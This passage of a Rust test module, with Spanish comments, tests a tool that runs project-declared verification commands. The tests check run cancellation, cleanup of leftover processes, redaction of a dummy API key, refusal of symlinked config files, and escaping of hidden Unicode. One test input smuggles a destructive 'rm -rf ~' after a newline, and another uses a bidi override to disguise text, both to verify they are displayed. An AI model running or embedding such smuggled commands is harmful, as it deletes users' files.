        assert!(runs.start(dir.clone(), 2, &quick, || {}));
        let deadline = Instant::now() + Duration::from_secs(20);
        let done = loop {
            let f = runs.finished();
            if !f.is_empty() || Instant::now() > deadline {
                break f;
            }
            std::thread::sleep(Duration::from_millis(20));
        };
        assert_eq!(done.len(), 1);
        assert_eq!(done[0].1, 2);
        assert_eq!(done[0].2.outcome, Outcome::Passed);
        assert!(!runs.running(&dir));

        // Cancelar a mano: termina enseguida y no espera los 30 s.
        let cancel = Arc::new(AtomicBool::new(false));
        let flag = cancel.clone();
        let cwd = dir.clone();
        let h = std::thread::spawn(move || run(slow(), &cwd, Duration::from_secs(60), 10, &flag));
        std::thread::sleep(Duration::from_millis(400));
        cancel.store(true, Ordering::Relaxed);
        let r = h.join().unwrap();
        assert_eq!(r.outcome, Outcome::Canceled);
        assert!(r.took < Duration::from_secs(10), "tardó {:?}", r.took);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_missing_folder_is_an_error_not_a_pass() {
        let r = go("echo x", Path::new("/no/existe/nictalope"), Duration::from_secs(5), 5);
        assert!(matches!(r.outcome, Outcome::Error(_)), "{:?}", r.outcome);
    }

    #[test]
    fn cleans_lines() {
        assert_eq!(clean_line(b"hola\r\n"), "hola");
        assert_eq!(clean_line(b"\x1b[31merror\x1b[0m: falla\n"), "error: falla");
        assert_eq!(clean_line(b"\x1b]8;;http://x\x07link\x1b]8;;\x1b\\ ok"), "link ok");
        assert_eq!(clean_line(b"  10%\r  50%\r 100% listo\n"), " 100% listo");
        assert_eq!(clean_line(b"a\tb\x07c"), "a\tbc");
        assert_eq!(clean_line(&[0x66, 0xff, 0x6f]), "f\u{fffd}o");
        let long = "x".repeat(MAX_LINE_CHARS * 2);
        assert_eq!(clean_line(long.as_bytes()).chars().count(), MAX_LINE_CHARS);
    }

    #[test]
    fn the_prompt_hides_secrets_and_survives_backticks() {
        let key = "sk-ant-api03-AbCdEfGhIjKlMnOpQrStUvWxYz0123456789AbCdEfGh";
        let tail = vec!["test falla".to_string(), format!("ANTHROPIC_API_KEY={key}"), "```".to_string()];
        let p = prompt("La verificación falló:", &tail);
        assert!(p.starts_with("La verificación falló:\n\n````text\n"), "{p}");
        assert!(p.ends_with("\n````"), "{p}");
        assert!(p.contains("test falla"));
        assert!(!p.contains(key), "la clave salió tal cual: {p}");
        assert!(!crate::secrets_guard::contains(&p));
    }

    #[test]
    fn long_output_without_newlines_stays_bounded() {
        let mut lines = Vec::new();
        // 10 MB sin un salto: se guarda lo justo de la línea, no los 10 MB.
        read_lines(std::io::repeat(b'x').take(10_000_000), MAX_LINE_BYTES, |l| lines.push(l.len()));
        assert_eq!(lines, [MAX_LINE_BYTES]);
        let line = clean_line(&vec![b'x'; MAX_LINE_BYTES]);
        assert!(line.ends_with('…'));
        // Las líneas normales salen enteras aunque crucen bloques de lectura.
        let text = format!("{}\nb\r\n\nc", "a".repeat(10_000));
        let mut got = Vec::new();
        read_lines(text.as_bytes(), 20_000, |l| got.push(String::from_utf8_lossy(l).into_owned()));
        assert_eq!(got, [format!("{}\n", "a".repeat(10_000)), "b\r\n".into(), "\n".into(), "c".into()]);
        // Un carácter de 4 bytes cortado igual termina con «…» (más de MAX_LINE_CHARS caracteres).
        let emoji = "🦉".repeat(MAX_LINE_BYTES);
        let mut cut = Vec::new();
        read_lines(emoji.as_bytes(), MAX_LINE_BYTES, |l| cut.push(clean_line(l)));
        assert_eq!(cut[0].chars().count(), MAX_LINE_CHARS);
        assert!(cut[0].ends_with('…'));
    }

    #[test]
    fn the_root_is_the_real_folder() {
        let dir = temp("root");
        std::fs::create_dir_all(dir.join(".git")).unwrap();
        std::fs::write(dir.join(project::FILE), "[verify]\ncommand = \"echo x\"\n").unwrap();
        let d = declared(&dir).unwrap().unwrap();
        assert_eq!(d.root, dir.canonicalize().unwrap());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)]
    #[test]
    fn a_symlinked_file_does_not_run_with_the_trust_of_its_target() {
        let dir = temp("symlink");
        for r in ["miapp", "clon"] {
            std::fs::create_dir_all(dir.join(r).join(".git")).unwrap();
        }
        let real = dir.join("miapp").join(project::FILE);
        std::fs::write(&real, "[verify]\ncommand = \"make check\"\n").unwrap();
        let store = dir.join("trusted.json");
        let mine = declared(&dir.join("miapp")).unwrap().unwrap();
        project::set_trusted_in(&store, &mine.file, &mine.hash);
        assert_eq!(gate_in(&store, &mine, true), Gate::Run);
        // Un repo ajeno con `.nictalope.toml -> ../miapp/.nictalope.toml`: no corre (ni pregunta).
        std::os::unix::fs::symlink("../miapp/.nictalope.toml", dir.join("clon").join(project::FILE)).unwrap();
        assert!(declared(&dir.join("clon")).is_err());
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// ¿Sigue vivo el proceso? Espera hasta unos segundos a que muera (y lo cosechen).
    #[cfg(unix)]
    fn dies(pid: i32) -> bool {
        let deadline = Instant::now() + Duration::from_secs(5);
        while Instant::now() < deadline {
            // Seguro: señal 0, solo pregunta si existe.
            if unsafe { libc::kill(pid, 0) } != 0 {
                return true;
            }
            std::thread::sleep(Duration::from_millis(20));
        }
        false
    }

    #[cfg(unix)]
    fn pid_in(file: &Path) -> i32 {
        let deadline = Instant::now() + Duration::from_secs(5);
        loop {
            if let Some(p) = std::fs::read_to_string(file).ok().and_then(|t| t.trim().parse().ok()) {
                return p;
            }
            assert!(Instant::now() < deadline, "no apareció {}", file.display());
            std::thread::sleep(Duration::from_millis(20));
        }
    }

    #[cfg(unix)]
    #[test]
    fn what_the_command_leaves_behind_dies_with_it() {
        let dir = temp("leftovers");
        // De fondo y sin las tuberías: igual se mata al terminar.
        let r = go("sleep 30 > /dev/null 2>&1 & echo $! > bg.pid; echo listo", &dir, Duration::from_secs(20), 10);
        assert_eq!(r.outcome, Outcome::Passed);
        assert!(dies(pid_in(&dir.join("bg.pid"))), "el proceso de fondo quedó vivo");
        // De fondo con las tuberías abiertas: no se espera los 30 s.
        let r = go("sleep 30 & echo $! > pipe.pid; exit 1", &dir, Duration::from_secs(20), 10);
        assert_eq!(r.outcome, Outcome::Failed(Some(1)));
        assert!(r.took < Duration::from_secs(5), "tardó {:?}", r.took);
        assert!(dies(pid_in(&dir.join("pipe.pid"))));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)]
    #[test]
    fn closing_the_pane_or_the_app_kills_the_run() {
        let dir = temp("orphans");
        let spec = |f: &str| Spec {
            command: format!("sleep 30 & echo $! > {f}; wait"),
            timeout: Duration::from_secs(60),
            tail_lines: 10,
        };
        std::fs::create_dir_all(dir.join("a")).unwrap();
        std::fs::create_dir_all(dir.join("b")).unwrap();
        let mut runs = Runs::default();
        runs.start(dir.join("a"), 1, &spec("../a.pid"), || {});
        runs.start(dir.join("b"), 2, &spec("../b.pid"), || {});
        let (a, b) = (pid_in(&dir.join("a.pid")), pid_in(&dir.join("b.pid")));
        // Se cerró el panel 1: su corrida (y el nieto) muere; la del 2 sigue.
        runs.retain_panes(|p| p == 2);
        assert!(dies(a), "la corrida del panel cerrado quedó viva");
        assert!(runs.running(&dir.join("b")));
        // Se cierra nictalope: no queda nada.
        runs.shutdown();
        assert!(dies(b), "la corrida quedó viva al cerrar");
        assert!(!runs.running(&dir.join("b")));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn the_trust_card_shows_what_really_runs() {
        assert_eq!(visible("cargo test -q"), "cargo test -q");
        assert_eq!(visible("make check\nrm -rf ~"), "make check\\nrm -rf ~");
        assert_eq!(visible("a\rb\tc\x1b[2K"), "a\\rb\\tc\\u{001B}[2K");
        // Bidi: con U+202E en el medio, «echo ok #cba» se vería «echo ok #abc».
        assert_eq!(visible("echo ok #\u{202E}cba"), "echo ok #\\u{202E}cba");
        assert_eq!(visible("x\u{200B}y\u{2066}z\u{FEFF}"), "x\\u{200B}y\\u{2066}z\\u{FEFF}");
        assert_eq!(visible("año ñandú 🦉"), "año ñandú 🦉");
        // Guion suave, CGJ, rellenos de Hangul, separador mongol, selector de variante, etiqueta.
        for c in [
            '\u{00AD}',
            '\u{034F}',
            '\u{115F}',
            '\u{1160}',
            '\u{180E}',
            '\u{3164}',
            '\u{FE00}',
            '\u{FE0F}',
            '\u{E0001}',
            '\u{E007F}',
        ] {
            assert_eq!(visible(&format!("a{c}b")), format!("a\\u{{{:04X}}}b", c as u32), "U+{:04X}", c as u32);
        }
        // Un `\n` escrito en el archivo no se confunde con un salto de línea de verdad.
        assert_eq!(visible(r"printf 'a\nb'"), r"printf 'a\\nb'");
        assert_ne!(visible("a\nb"), visible(r"a\nb"));
        assert_eq!(visible(r"C:\repo"), r"C:\\repo");
    }

    #[test]
    fn only_pastes_into_a_live_agent() {
        assert!(can_paste(true));
        assert!(!can_paste(false), "un shell ejecutaría cada línea");
    }
}
